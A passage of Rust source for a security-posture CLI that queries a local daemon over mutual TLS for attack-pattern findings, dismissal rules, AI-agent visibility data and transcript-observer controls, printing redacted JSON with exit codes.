/// `llm_decision`, etc.). This is the canonical FP corpus capture input:
/// the trace can be replayed deterministically through the detector to
/// validate suppression-hook changes against historical false positives
/// without re-running the original live scenario.
///
/// When `report_id` is `None`, resolves the latest in-memory report by first
/// calling `get_attack_pattern_findings` and extracting its `report_id`. This
/// is the `--latest` CLI path.
///
/// Exit codes:
///   0                       -- printed trace JSON (or `{"trace": null}` when no trace is stored)
///   ERROR_CODE_PARAM        -- daemon has no current report to resolve `--latest` against
///   ERROR_CODE_SERVER_ERROR -- RPC failed or response was unparseable
pub fn background_attack_pattern_debug_trace(report_id: Option<String>) -> i32 {
    let resolved_id = match report_id {
        Some(id) if !id.trim().is_empty() => id.trim().to_string(),
        _ => {
            // Resolve latest report_id from get_attack_pattern_findings.
            match rpc_get_attack_pattern_findings(
                &EDAMAME_CA_PEM,
                &EDAMAME_CLIENT_PEM,
                &EDAMAME_CLIENT_KEY,
                &EDAMAME_TARGET,
            ) {
                Ok(result) => {
                    let inner: serde_json::Value = match serde_json::from_str(&result) {
                        Ok(v) => v,
                        Err(e) => {
                            eprintln!(
                                "Error parsing vulnerability findings JSON: {} -- raw: {}",
                                e,
                                raw_for_print(&result)
                            );
                            return ERROR_CODE_SERVER_ERROR;
                        }
                    };
                    match inner.get("report_id").and_then(|v| v.as_str()) {
                        Some(id) if !id.is_empty() => id.to_string(),
                        _ => {
                            eprintln!(
                                "No current vulnerability report available; daemon may not have run a detector tick yet."
                            );
                            return ERROR_CODE_PARAM;
                        }
                    }
                }
                Err(e) => {
                    eprintln!("Error resolving latest report_id: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            }
        }
    };

    match rpc_get_attack_pattern_debug_trace(
        resolved_id.clone(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let trace: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!(
                        "Error parsing vulnerability debug trace JSON: {} -- raw: {}",
                        e,
                        raw_for_print(&result)
                    );
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            match serde_json::to_string_pretty(&for_print(trace)) {
                Ok(pretty) => println!("{}", pretty),
                Err(e) => {
                    eprintln!("Error formatting vulnerability debug trace JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            }
            0
        }
        Err(e) => {
            eprintln!(
                "Error getting vulnerability debug trace (report_id={}): {}",
                resolved_id, e
            );
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// The export of one finding as posture prints it, or why there is none.
///
/// `raw` is the daemon's answer to `export_attack_pattern_finding_details`:
/// `{"success": true, "details": {...}}`, or `success: false` with a reason
/// (a key the history does not hold). The envelope is printed whole, redacted
/// like every other answer ([`for_print`]).
fn finding_details_output(raw: &str) -> Result<String, (i32, String)> {
    let answer: serde_json::Value = serde_json::from_str(raw).map_err(|e| {
        (
            ERROR_CODE_SERVER_ERROR,
            format!(
                "Error parsing the finding's details: {} -- raw: {}",
                e,
                raw_for_print(raw)
            ),
        )
    })?;
    if answer["success"] != serde_json::Value::Bool(true) {
        let reason = answer["error"].as_str().unwrap_or("no reason given");
        return Err((
            ERROR_CODE_PARAM,
            format!("No details for this finding: {}", raw_for_print(reason)),
        ));
    }
    serde_json::to_string_pretty(&for_print(answer)).map_err(|e| {
        (
            ERROR_CODE_SERVER_ERROR,
            format!("Error formatting the finding's details: {}", e),
        )
    })
}

/// Print the details of one attack pattern finding: the finding, the detector
/// input it was graded from and where it was recorded.
///
/// The daemon keeps that input with the finding, so this answers for a finding
/// of any earlier pass, where the debug trace holds the latest pass only.
///
/// Exit codes:
///   0                       -- printed the JSON
///   ERROR_CODE_PARAM        -- the history holds no finding with this key
///   ERROR_CODE_SERVER_ERROR -- the daemon did not answer, or not with JSON
pub fn background_attack_pattern_finding_details(finding_key: String) -> i32 {
    let request = serde_json::json!({ "finding_key": finding_key }).to_string();
    let answer = match rpc_export_attack_pattern_finding_details(
        request,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(answer) => answer,
        Err(e) => {
            eprintln!("Error getting the finding's details: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };
    match finding_details_output(&answer) {
        Ok(text) => {
            println!("{}", text);
            0
        }
        Err((code, message)) => {
            eprintln!("{}", message);
            code
        }
    }
}

pub fn background_attack_pattern_reset_suppressions() -> i32 {
    match rpc_reset_attack_pattern_suppressions(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing reset result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            if json["success"].as_bool().unwrap_or(false) {
                if json["changed"].as_bool().unwrap_or(true) {
                    println!("Vulnerability suppressions reset.");
                } else {
                    println!("No dismissed findings to reset.");
                }
                0
            } else {
                eprintln!(
                    "Failed to reset vulnerability suppressions: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error resetting vulnerability suppressions: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_clear_attack_pattern_history() -> i32 {
    match rpc_clear_attack_pattern_history(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(_) => {
            println!("Vulnerability history cleared.");
            0
        }
        Err(e) => {
            eprintln!("Error clearing vulnerability history: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agentic_dismiss_with_scope(request_json: String) -> i32 {
    if request_json.trim().is_empty() {
        eprintln!("Dismiss-with-scope request JSON cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_agentic_dismiss_with_scope(
        request_json,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing dismiss-with-scope result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            if json["success"].as_bool().unwrap_or(false) {
                // Core 2.0 answers a bare `{"success": true}`: the rule id is
                // listed by `agentic-list-dismissal-rules`.
                println!("Dismissal rule created.");
                0
            } else {
                eprintln!(
                    "Failed to create dismissal rule: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error creating dismissal rule: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agentic_list_dismissal_rules(domain: Option<String>) -> i32 {
    let domain = domain
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .unwrap_or("");
    match rpc_agentic_list_dismissal_rules(
        domain.to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing dismissal rules JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            if !json["success"].as_bool().unwrap_or(false) {
                eprintln!(
                    "Failed to list dismissal rules: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                return ERROR_CODE_SERVER_ERROR;
            }
            match serde_json::to_string_pretty(&for_print(json)) {
                Ok(pretty) => println!("{}", pretty),
                Err(e) => {
                    eprintln!("Error formatting dismissal rules JSON: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            }
            0
        }
        Err(e) => {
            eprintln!("Error listing dismissal rules: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agentic_remove_dismissal_rule(rule_id: String) -> i32 {
    if rule_id.trim().is_empty() {
        eprintln!("Dismissal rule id cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_agentic_remove_dismissal_rule(
        rule_id.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => {
            let json: serde_json::Value = match serde_json::from_str(&result) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("Error parsing remove-rule result: {}", e);
                    return ERROR_CODE_SERVER_ERROR;
                }
            };
            if json["success"].as_bool().unwrap_or(false) {
                if json["removed"].as_bool().unwrap_or(true) {
                    println!("Dismissal rule removed.");
                } else {
                    println!("No matching dismissal rule found.");
                }
                0
            } else {
                eprintln!(
                    "Failed to remove dismissal rule: {}",
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!("Error removing dismissal rule: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ===========================================================================
// Agent Visibility + Transcript Observer (MVP)
//
// Reads return JSON strings (same convention as vulnerability findings); we
// parse + pretty-print. Mutators return a {"success": bool, ...} envelope.
// ===========================================================================

/// Pretty-print a JSON string returned by a visibility/observer read RPC.
fn print_visibility_json(raw: &str, label: &str) -> i32 {
    match serde_json::from_str::<serde_json::Value>(raw) {
        Ok(value) => match serde_json::to_string_pretty(&for_print(value)) {
            Ok(pretty) => {
                println!("{}", pretty);
                0
            }
            Err(e) => {
                eprintln!("Error formatting {} JSON: {}", label, e);
                ERROR_CODE_SERVER_ERROR
            }
        },
        Err(e) => {
            eprintln!(
                "Error parsing {} JSON: {} -- raw: {}",
                label,
                e,
                raw_for_print(raw)
            );
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Validate + pretty-print a `{"success": bool, ...}` envelope returned by a
/// visibility/observer mutator RPC. Exit code reflects `success`.
fn print_visibility_envelope(raw: &str, label: &str) -> i32 {
    match serde_json::from_str::<serde_json::Value>(raw) {
        Ok(json) => {
            if json["success"].as_bool().unwrap_or(false) {
                match serde_json::to_string_pretty(&for_print(json)) {
                    Ok(pretty) => println!("{}", pretty),
                    Err(_) => println!("{}", raw_for_print(raw)),
                }
                0
            } else {
                eprintln!(
                    "{} failed: {}",
                    label,
                    json["error"].as_str().unwrap_or("Unknown")
                );
                ERROR_CODE_SERVER_ERROR
            }
        }
        Err(e) => {
            eprintln!(
                "Error parsing {} result: {} -- raw: {}",
                label,
                e,
                raw_for_print(raw)
            );
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Dump the agent fleet overview rollup (spend, sessions, errors, waste,
/// top agents) as pretty-printed JSON.
pub fn background_agent_fleet_overview(window_minutes: u64) -> i32 {
    match rpc_get_agent_fleet_overview(
        window_minutes,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "agent fleet overview"),
        Err(e) => {
            eprintln!("Error getting agent fleet overview: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Dump deterministic tool-failure clusters (tool x error class) as
/// pretty-printed JSON. `agent_type` empty means all agents.
pub fn background_agent_failure_clusters(window_minutes: u64, agent_type: String) -> i32 {
    match rpc_get_agent_failure_clusters(
        window_minutes,
        agent_type,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "agent failure clusters"),
        Err(e) => {
            eprintln!("Error getting agent failure clusters: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Dump operator-set per-agent daily budgets joined with today's actuals
/// as pretty-printed JSON.
pub fn background_agent_budgets() -> i32 {
    match rpc_get_agent_budgets(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "agent budgets"),
        Err(e) => {
            eprintln!("Error getting agent budgets: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Set or clear the daily budget for one agent type (operator-only). A cap
/// of 0 clears that axis; when both axes are cleared the entry is removed.
pub fn background_set_agent_budget(
    agent_type: String,
    daily_cost_usd_cap: f64,
    daily_token_cap: u64,
) -> i32 {
    match rpc_set_agent_budget(
        agent_type,
        daily_cost_usd_cap,
        daily_token_cap,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Set agent budget"),
        Err(e) => {
            eprintln!("Error setting agent budget: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agent_visibility_refresh() -> i32 {
    match rpc_refresh_agent_visibility(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Agent visibility refresh"),
        Err(e) => {
            eprintln!("Error refreshing agent visibility: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_visibility_summary() -> i32 {
    match rpc_get_visibility_summary(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(summary) => match serde_json::to_string_pretty(&summary) {
            Ok(pretty) => {
                println!("{}", pretty);
                0
            }
            Err(e) => {
                eprintln!("Error formatting visibility summary: {}", e);
                ERROR_CODE_SERVER_ERROR
            }
        },
        Err(e) => {
            eprintln!("Error getting visibility summary: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_mcp_inventory() -> i32 {
    match rpc_get_mcp_inventory(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "MCP inventory"),
        Err(e) => {
            eprintln!("Error getting MCP inventory: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_mcp_findings() -> i32 {
    match rpc_get_mcp_findings(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "MCP findings"),
        Err(e) => {
            eprintln!("Error getting MCP findings: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agent_component_inventories() -> i32 {
    match rpc_get_agent_component_inventories(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Agent component inventories"),
        Err(e) => {
            eprintln!("Error getting agent component inventories: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_capability_graph() -> i32 {
    match rpc_get_capability_graph(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Capability graph"),
        Err(e) => {
            eprintln!("Error getting capability graph: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_recursion_risk() -> i32 {
    match rpc_get_recursion_risk(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Recursion risk"),
        Err(e) => {
            eprintln!("Error getting recursion risk: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agent_inventory() -> i32 {
    match rpc_get_agent_inventory(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Agent inventory"),
        Err(e) => {
            eprintln!("Error getting agent inventory: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_graph_reachability() -> i32 {
    match rpc_get_graph_reachability(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Graph reachability"),
        Err(e) => {
            eprintln!("Error getting graph reachability: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_effective_capabilities() -> i32 {
    match rpc_get_effective_capabilities(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Effective capabilities"),
        Err(e) => {
            eprintln!("Error getting effective capabilities: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_metrics_history(family: String, granularity: String, range_minutes: u64) -> i32 {
    match rpc_get_metrics_history(
        family,
        granularity,
        range_minutes,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Metrics history"),
        Err(e) => {
            eprintln!("Error getting metrics history: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_augmentation_report(window_minutes: u64) -> i32 {
    match rpc_get_self_augmentation_report(
        window_minutes,
        String::new(),
        String::new(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Self-augmentation report"),
        Err(e) => {
            eprintln!("Error getting self-augmentation report: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_mcp_endpoints() -> i32 {
    match rpc_get_mcp_endpoints(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "MCP endpoints"),
        Err(e) => {
            eprintln!("Error getting MCP endpoints: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_visibility_capture_tier() -> i32 {
    match rpc_get_visibility_capture_tier(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(tier) => match serde_json::to_string_pretty(&tier) {
            Ok(pretty) => {
                println!("{}", pretty);
                0
            }
            Err(e) => {
                eprintln!("Error formatting visibility capture tier: {}", e);
                ERROR_CODE_SERVER_ERROR
            }
        },
        Err(e) => {
            eprintln!("Error getting visibility capture tier: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_set_visibility_capture_tier(tier: String) -> i32 {
    if tier.trim().is_empty() {
        eprintln!("Capture tier cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_set_visibility_capture_tier(
        tier.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Set visibility capture tier"),
        Err(e) => {
            eprintln!("Error setting visibility capture tier: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ---------------------------------------------------------------------------
// INC-5 Flight Recorder
// ---------------------------------------------------------------------------

pub fn background_refresh_run_provenance() -> i32 {
    match rpc_refresh_run_provenance(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Refresh run provenance"),
        Err(e) => {
            eprintln!("Error refreshing run provenance: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_list_recent_runs() -> i32 {
    match rpc_list_recent_runs(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Recent runs"),
        Err(e) => {
            eprintln!("Error listing recent runs: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_run_provenance(run_id: String) -> i32 {
    if run_id.trim().is_empty() {
        eprintln!("Run id cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_get_run_provenance(
        run_id.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Run provenance"),
        Err(e) => {
            eprintln!("Error getting run provenance: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_explain_run_event(run_id: String, event_id: String) -> i32 {
    if run_id.trim().is_empty() || event_id.trim().is_empty() {
        eprintln!("Run id and event id cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_explain_run_event(
        run_id.trim().to_string(),
        event_id.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Run event explanation"),
        Err(e) => {
            eprintln!("Error explaining run event: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ---------------------------------------------------------------------------
// INC-6 Drift Timeline
// ---------------------------------------------------------------------------

pub fn background_refresh_agent_drift() -> i32 {
    match rpc_refresh_agent_drift(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Refresh agent drift"),
        Err(e) => {
            eprintln!("Error refreshing agent drift: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agent_drift() -> i32 {
    match rpc_get_agent_drift(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Agent drift"),
        Err(e) => {
            eprintln!("Error getting agent drift: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_agent_drift_timeline(agent_key: String) -> i32 {
    if agent_key.trim().is_empty() {
        eprintln!("Agent key cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_get_agent_drift_timeline(
        agent_key.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Agent drift timeline"),
        Err(e) => {
            eprintln!("Error getting agent drift timeline: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_explain_agent_drift(agent_key: String, event_id: String) -> i32 {
    if agent_key.trim().is_empty() || event_id.trim().is_empty() {
        eprintln!("Agent key and event id cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_explain_agent_drift(
        agent_key.trim().to_string(),
        event_id.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Agent drift explanation"),
        Err(e) => {
            eprintln!("Error explaining agent drift: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ---------------------------------------------------------------------------
// INC-7 Data-Flow Map
// ---------------------------------------------------------------------------

pub fn background_refresh_dataflow_maps() -> i32 {
    match rpc_refresh_dataflow_maps(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Refresh data-flow maps"),
        Err(e) => {
            eprintln!("Error refreshing data-flow maps: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_dataflow_maps() -> i32 {
    match rpc_get_dataflow_maps(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Data-flow maps"),
        Err(e) => {
            eprintln!("Error getting data-flow maps: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_dataflow_map(agent_type: String) -> i32 {
    if agent_type.trim().is_empty() {
        eprintln!("Agent type cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_get_dataflow_map(
        agent_type.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Data-flow map"),
        Err(e) => {
            eprintln!("Error getting data-flow map: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ---------------------------------------------------------------------------
// INC-8 Memory & RAG inventory
// ---------------------------------------------------------------------------

pub fn background_refresh_memory_inventory() -> i32 {
    match rpc_refresh_memory_inventory(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Refresh memory inventory"),
        Err(e) => {
            eprintln!("Error refreshing memory inventory: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_memory_inventory() -> i32 {
    match rpc_get_memory_inventory(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Memory inventory"),
        Err(e) => {
            eprintln!("Error getting memory inventory: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

// ---------------------------------------------------------------------------
// INC-9 A2A mapping
// ---------------------------------------------------------------------------

pub fn background_refresh_a2a_graph() -> i32 {
    match rpc_refresh_a2a_graph(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Refresh A2A graph"),
        Err(e) => {
            eprintln!("Error refreshing A2A graph: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_a2a_graph() -> i32 {
    match rpc_get_a2a_graph(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "A2A graph"),
        Err(e) => {
            eprintln!("Error getting A2A graph: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_observer_status() -> i32 {
    match rpc_get_transcript_observer_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_json(&result, "Transcript observer status"),
        Err(e) => {
            eprintln!("Error getting transcript observer status: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_observer_set_enabled(agent_type: String, enabled: bool) -> i32 {
    if agent_type.trim().is_empty() {
        eprintln!("Agent type cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_set_transcript_observer_enabled(
        agent_type.trim().to_string(),
        enabled,
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(
            &result,
            if enabled {
                "Observer enable"
            } else {
                "Observer disable"
            },
        ),
        Err(e) => {
            eprintln!("Error setting transcript observer state: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_observer_tick(agent_type: String) -> i32 {
    if agent_type.trim().is_empty() {
        eprintln!("Agent type cannot be empty");
        return ERROR_CODE_PARAM;
    }
    match rpc_run_transcript_observer_tick_for(
        agent_type.trim().to_string(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(result) => print_visibility_envelope(&result, "Observer tick"),
        Err(e) => {
            eprintln!("Error running transcript observer tick: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

/// Core's busy outcome: another processing run held the slot, and the reply
/// is the single `AGENTIC_PROCESSING_BUSY_TODO_ID` entry, nothing else.
fn is_processing_busy(results: &AgenticResultsAPI) -> bool {
    results.auto_resolved.is_empty()
        && results.requires_confirmation.is_empty()
        && results.escalated.is_empty()
        && results.failed.len() == 1
        && results.failed[0].todo_id
            == edamame_core::agentic::types::AGENTIC_PROCESSING_BUSY_TODO_ID
}

/// Process security todos with AI in background mode
pub fn background_process_agentic(mode: &str) {
    info!(
        "AI Assistant: Starting automated todo processing (mode: {})",
        mode
    );

    // Supported CLI/daemon modes: auto (execute) or analyze (recommendations only)
    let Some(confirmation_level) = agentic_level_for_mode(mode) else {
        warn!(
